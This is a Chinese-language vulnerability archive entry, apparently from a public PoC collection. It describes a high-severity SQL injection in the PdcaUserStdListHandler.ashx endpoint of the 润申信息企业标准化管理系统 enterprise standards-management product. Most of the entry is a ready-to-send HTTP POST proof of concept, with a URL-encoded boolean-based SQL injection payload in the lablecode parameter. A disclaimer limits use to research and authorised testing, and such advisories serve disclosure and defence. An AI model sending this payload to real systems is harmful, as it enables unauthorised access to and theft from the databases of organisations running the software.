---
title: 润申信息企业标准化管理系统 PdcaUserStdListHandler.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 润申信息企业标准化管理系统
published: '2025-08-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9863.html
biupoc_url: https://poc.biu.life/ti/PONjVkn1u8SOqpEqplPEiVZBw3rB1TKH_lsV4CgCVNVDbVnP7wJZGpDfnOQKoJe3qd8TsLV-EbPMRtIihPVeM8dz2FFe-VJXLYKGjeieBuRxMS9IuRNA20wEIbnzq9wp20PJRYSH7D7p9BCg1SM
references:
- https://www.ddpoc.com/DVB-2025-9863.html
- https://github.com/leyiang12138/-POC-/tree/main/%E6%B6%A6%E7%94%B3%E4%BF%A1%E6%81%AF%E4%BC%81%E4%B8%9A%E6%A0%87%E5%87%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20PdcaUserStdListHandler.ashx%20SQL%E6%B3%A8%E5%85%A5
- https://gravity.vd.wiki/list/bec/
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
- https://www.gm7.org/archives/32778
---

# 润申信息企业标准化管理系统 PdcaUserStdListHandler.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PONjVkn1u8SOqpEqplPEiVZBw3rB1TKH_lsV4CgCVNVDbVnP7wJZGpDfnOQKoJe3qd8TsLV-EbPMRtIihPVeM8dz2FFe-VJXLYKGjeieBuRxMS9IuRNA20wEIbnzq9wp20PJRYSH7D7p9BCg1SM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：润申信息企业标准化管理系统
- **收录日期**：2025-08-05
- **PoC 状态**：Public

## 描述

润申信息企业标准化管理系统 PdcaUserStdListHandler.ashx接口存在SQL注入漏洞,lablecode参数存在注入，没用对传入的参数进行严格校验导致存在sqlz注入

## PoC

```http
POST /PDCA/ashx/PdcaUserStdListHandler.ashx?action=GetDataBy HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Content-Length: 232
Connection: close

code=1&lablecode=-9458%29+OR+5511+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28112%29%2BCHAR%28112%29%2BCHAR%28113%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%285511%3D5511%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28120%29%2BCHAR%28107%29%2BCHAR%28107%29%2BCHAR%28113%29%29%29--+XeuQ&LableName=&page=1&rows=20
```

独立文件：[`pocs/2025/2025_润申信息企业标准化管理系统-pdcauserstdlisthandler-ashx-sql注入漏洞.http`](../../pocs/2025/2025_润申信息企业标准化管理系统-pdcauserstdlisthandler-ashx-sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9863.html
- https://github.com/leyiang12138/-POC-/tree/main/%E6%B6%A6%E7%94%B3%E4%BF%A1%E6%81%AF%E4%BC%81%E4%B8%9A%E6%A0%87%E5%87%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20PdcaUserStdListHandler.ashx%20SQL%E6%B3%A8%E5%85%A5
- https://gravity.vd.wiki/list/bec/
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
- https://www.gm7.org/archives/32778
